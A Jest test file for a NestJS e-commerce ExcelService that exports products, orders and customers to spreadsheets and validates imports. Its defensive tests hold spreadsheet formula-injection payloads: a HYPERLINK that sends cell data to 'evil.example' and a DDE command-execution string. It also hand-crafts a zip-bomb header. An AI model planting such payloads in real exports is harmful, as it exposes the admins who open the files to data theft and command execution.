import * as ExcelJS from "exceljs";
import { BadRequestException } from "@nestjs/common";
import { ExcelService } from "./excel.service";

describe("ExcelService", () => {
  let service: ExcelService;
  let prisma: any;
  let auditLogService: any;

  beforeEach(() => {
    prisma = {
      product: {
        findMany: jest.fn().mockResolvedValue([]),
        findUnique: jest.fn(),
        create: jest.fn(),
      },
      order: {
        findMany: jest.fn().mockResolvedValue([]),
      },
      user: {
        findMany: jest.fn().mockResolvedValue([]),
      },
      productVariant: {
        findMany: jest.fn().mockResolvedValue([]),
        upsert: jest.fn(),
        updateMany: jest.fn().mockResolvedValue({ count: 1 }),
        findUnique: jest.fn().mockResolvedValue(null),
      },
      category: {
        findFirst: jest.fn(),
        create: jest.fn(),
      },
      $queryRaw: jest.fn().mockResolvedValue([]),
      $transaction: jest.fn((cb) => cb(prisma)),
    };
    auditLogService = {
      record: jest.fn().mockResolvedValue({}),
    };
    service = new ExcelService(prisma as any, auditLogService as any);
  });

  it("exports products as Buffer", async () => {
    const buffer = await service.exportProducts();
    expect(Buffer.isBuffer(buffer)).toBe(true);
  });

  it("exports orders as Buffer", async () => {
    const buffer = await service.exportOrders();
    expect(Buffer.isBuffer(buffer)).toBe(true);
  });

  describe("spreadsheet formula injection (shopper-controlled text opened by the admin in Excel)", () => {
    const EVIL = ['=HYPERLINK("http://evil.example/?"&A1,"x")', "+cmd|' /C calc'!A0", "-2+3", "@SUM(1+1)"];

    async function readColumn(buffer: Buffer, column: number): Promise<string[]> {
      const wb = new ExcelJS.Workbook();
      // exceljs declares its own Buffer interface that Node's generic Buffer does not satisfy structurally
      await wb.xlsx.load(buffer as unknown as Parameters<ExcelJS.Xlsx["load"]>[0]);
      const ws = wb.worksheets[0];
      const values: string[] = [];
      ws.eachRow((row, n) => {
        if (n > 1) values.push(String(row.getCell(column).value));
      });
      return values;
    }

    it("exportOrders neutralizes customer name and e-mail cells", async () => {
      prisma.order.findMany.mockResolvedValue(
        EVIL.map((v, i) => ({
          orderNumber: `RIV-${i}`,
          status: "PENDING",
          paymentStatus: "PENDING",
          customerName: v,
          customerEmail: v,
          totalAmount: { toString: () => "10" },
          createdAt: new Date(),
        })),
      );
      const buffer = await service.exportOrders();
      expect(await readColumn(buffer, 4)).toEqual(EVIL.map((v) => `'${v}`));
      expect(await readColumn(buffer, 5)).toEqual(EVIL.map((v) => `'${v}`));
    });

    it("exportCustomers neutralizes the full name", async () => {
      prisma.user.findMany.mockResolvedValue(
        EVIL.map((v, i) => ({
          id: `u${i}`,
          fullName: v,
          email: `u${i}@x.test`,
          emailVerifiedAt: null,
          createdAt: new Date(),
        })),
      );
      expect(await readColumn(await service.exportCustomers(), 2)).toEqual(EVIL.map((v) => `'${v}`));
    });

    it("exportProducts neutralizes the product name", async () => {
      prisma.product.findMany.mockResolvedValue(
        EVIL.map((v, i) => ({
          name: v,
          slug: `p${i}`,
          category: { name: "C" },
          price: { toString: () => "10" },
          compareAtPrice: null,
          status: "ACTIVE",
          variants: [],
        })),
      );
      expect(await readColumn(await service.exportProducts(), 1)).toEqual(EVIL.map((v) => `'${v}`));
    });
  });

  it("throws BadRequestException when importing an invalid Excel buffer", async () => {
    const invalidBuffer = Buffer.from("not-an-excel-file");
    await expect(service.importProducts(invalidBuffer)).rejects.toBeInstanceOf(BadRequestException);
  });

  it("CLR-01 a variant created by the import gets the default colour explicitly (no schema default)", async () => {
    const wb = new ExcelJS.Workbook();
    const ws = wb.addWorksheet("Products");
    ws.addRow(["name", "slug", "category", "price", "", "", "sku", "size", "stock"]);
    ws.addRow(["Dress", "dress-1", "Dresses", "100", "", "", "SKU-1", "M", "3"]);
    const buffer = Buffer.from(await wb.xlsx.writeBuffer());
    prisma.category.findFirst.mockResolvedValue({ id: "c1" });
    prisma.product.findUnique.mockResolvedValue({ id: "p1" });
    await service.importProducts(buffer, "admin");
    expect(prisma.productVariant.upsert).toHaveBeenCalledWith(
      expect.objectContaining({
        create: expect.objectContaining({ colorHex: "#945958" }),
      }),
    );
    // an existing variant keeps its colour: the update branch does not touch it
    const call = prisma.productVariant.upsert.mock.calls[0][0];
    expect(call.update).not.toHaveProperty("colorHex");
  });

  describe("import hardening (RIV-REV-023/027/030/031/032)", () => {
    const HEADER = ["name", "slug", "category", "price", "", "", "sku", "size", "stock"];
    const make = async (rows: unknown[][], header: unknown[] = HEADER) => {
      const wb = new ExcelJS.Workbook();
      const ws = wb.addWorksheet("Products");
      ws.addRow(header);
      rows.forEach((r) => ws.addRow(r));
      return Buffer.from(await wb.xlsx.writeBuffer());
    };
    const prod = (over: Record<number, unknown> = {}) => {
      const r: unknown[] = ["Dress", "dress-1", "Dresses", "100", "", "", "SKU-1", "M", "3"];
      Object.entries(over).forEach(([i, v]) => (r[Number(i)] = v));
      return r;
    };
    beforeEach(() => {
      prisma.category.findFirst.mockResolvedValue({ id: "c1" });
      prisma.product.findUnique.mockResolvedValue({ id: "p1" });
    });

    it.each([
      ["price with trailing text", { 3: "12abc" }],
      ["price with 3 decimals", { 3: "10.123" }],
      ["negative price", { 3: "-5" }],
      ["scientific notation", { 3: "1e3" }],
      ["stock fractional", { 8: "5.9" }],
      ["stock with trailing text", { 8: "5abc" }],
      ["negative stock", { 8: "-2" }],
      ["unknown size", { 7: "XXL" }],
    ])("rejects %s and imports nothing", async (_n, over) => {
      await expect(service.importProducts(await make([prod(over as Record<number, unknown>)]))).rejects.toBeInstanceOf(
        BadRequestException,
      );
      expect(prisma.productVariant.upsert).not.toHaveBeenCalled();
    });

    it("accepts plain money and whole numbers", async () => {
      const r = await service.importProducts(await make([prod({ 3: "99.5", 8: "0" })]));
      expect(r.rowsImported).toBe(1);
      expect(prisma.productVariant.upsert.mock.calls[0][0].create).toMatchObject({ price: 99.5, stock: 0 });
    });

    it("rejects a duplicate SKU in the file (case-insensitive) naming both rows", async () => {
      const buf = await make([prod(), prod({ 1: "dress-2", 6: "sku-1" })]);
      await expect(service.importProducts(buf)).rejects.toThrow(/rows 2 and 3/);
      expect(prisma.productVariant.upsert).not.toHaveBeenCalled();
    });

    it("RIV-REV-023: a SKU owned by another product is refused, not overwritten", async () => {
      prisma.productVariant.findUnique.mockResolvedValue({
        productId: "OTHER",
      });
      await expect(service.importProducts(await make([prod()]))).rejects.toThrow(/belongs to a different product/);
      expect(prisma.productVariant.upsert).not.toHaveBeenCalled();
    });

    it("skips the N/A placeholder rows the product export writes for variant-less products", async () => {
      const r = await service.importProducts(await make([prod(), prod({ 1: "plain", 6: "N/A", 7: "N/A", 8: 0 })]));
      expect(r).toMatchObject({ rowsImported: 1, skippedPlaceholderRows: 1 });
    });

    it("rejects files over the size limit, non-zip bytes and a zip bomb before parsing", async () => {
      await expect(service.importProducts(Buffer.alloc(2 * 1024 * 1024 + 1))).rejects.toThrow(/between 1 byte/);
      await expect(
        service.importProducts(Buffer.from("PK\u0003\u0004 but not really a zip file at all........")),
      ).rejects.toBeInstanceOf(BadRequestException);
      // a real zip whose central directory claims 1 GB uncompressed
      const buf = await make([prod()]);
      const eocd = buf.lastIndexOf(Buffer.from([0x50, 0x4b, 0x05, 0x06]));
      const cd = buf.readUInt32LE(eocd + 16);
      buf.writeUInt32LE(1024 * 1024 * 1024, cd + 24);
      await expect(service.importProducts(buf)).rejects.toThrow(/expands to more than/);
    });

    it("rejects a worksheet with too many rows", async () => {
      const rows = Array.from({ length: 5001 }, (_v, i) => prod({ 1: `s-${i}`, 6: `K-${i}` }));
      await expect(service.importProducts(await make(rows))).rejects.toThrow(/too large/);
    });

    it("inventory: malformed numbers and duplicate SKUs are rejected before any write", async () => {
      const inv = async (rows: unknown[][]) => make(rows, ["sku", "stock", "expected"]);
      await expect(service.importInventory(await inv([["A", "5x"]]))).rejects.toBeInstanceOf(BadRequestException);
      await expect(service.importInventory(await inv([["A", "-1"]]))).rejects.toBeInstanceOf(BadRequestException);
      await expect(
        service.importInventory(
          await inv([
            ["A", "1"],
            ["a", "2"],
          ]),
        ),
      ).rejects.toThrow(/rows 2 and 3/);
      expect(prisma.$transaction).not.toHaveBeenCalled();
    });
  });
});
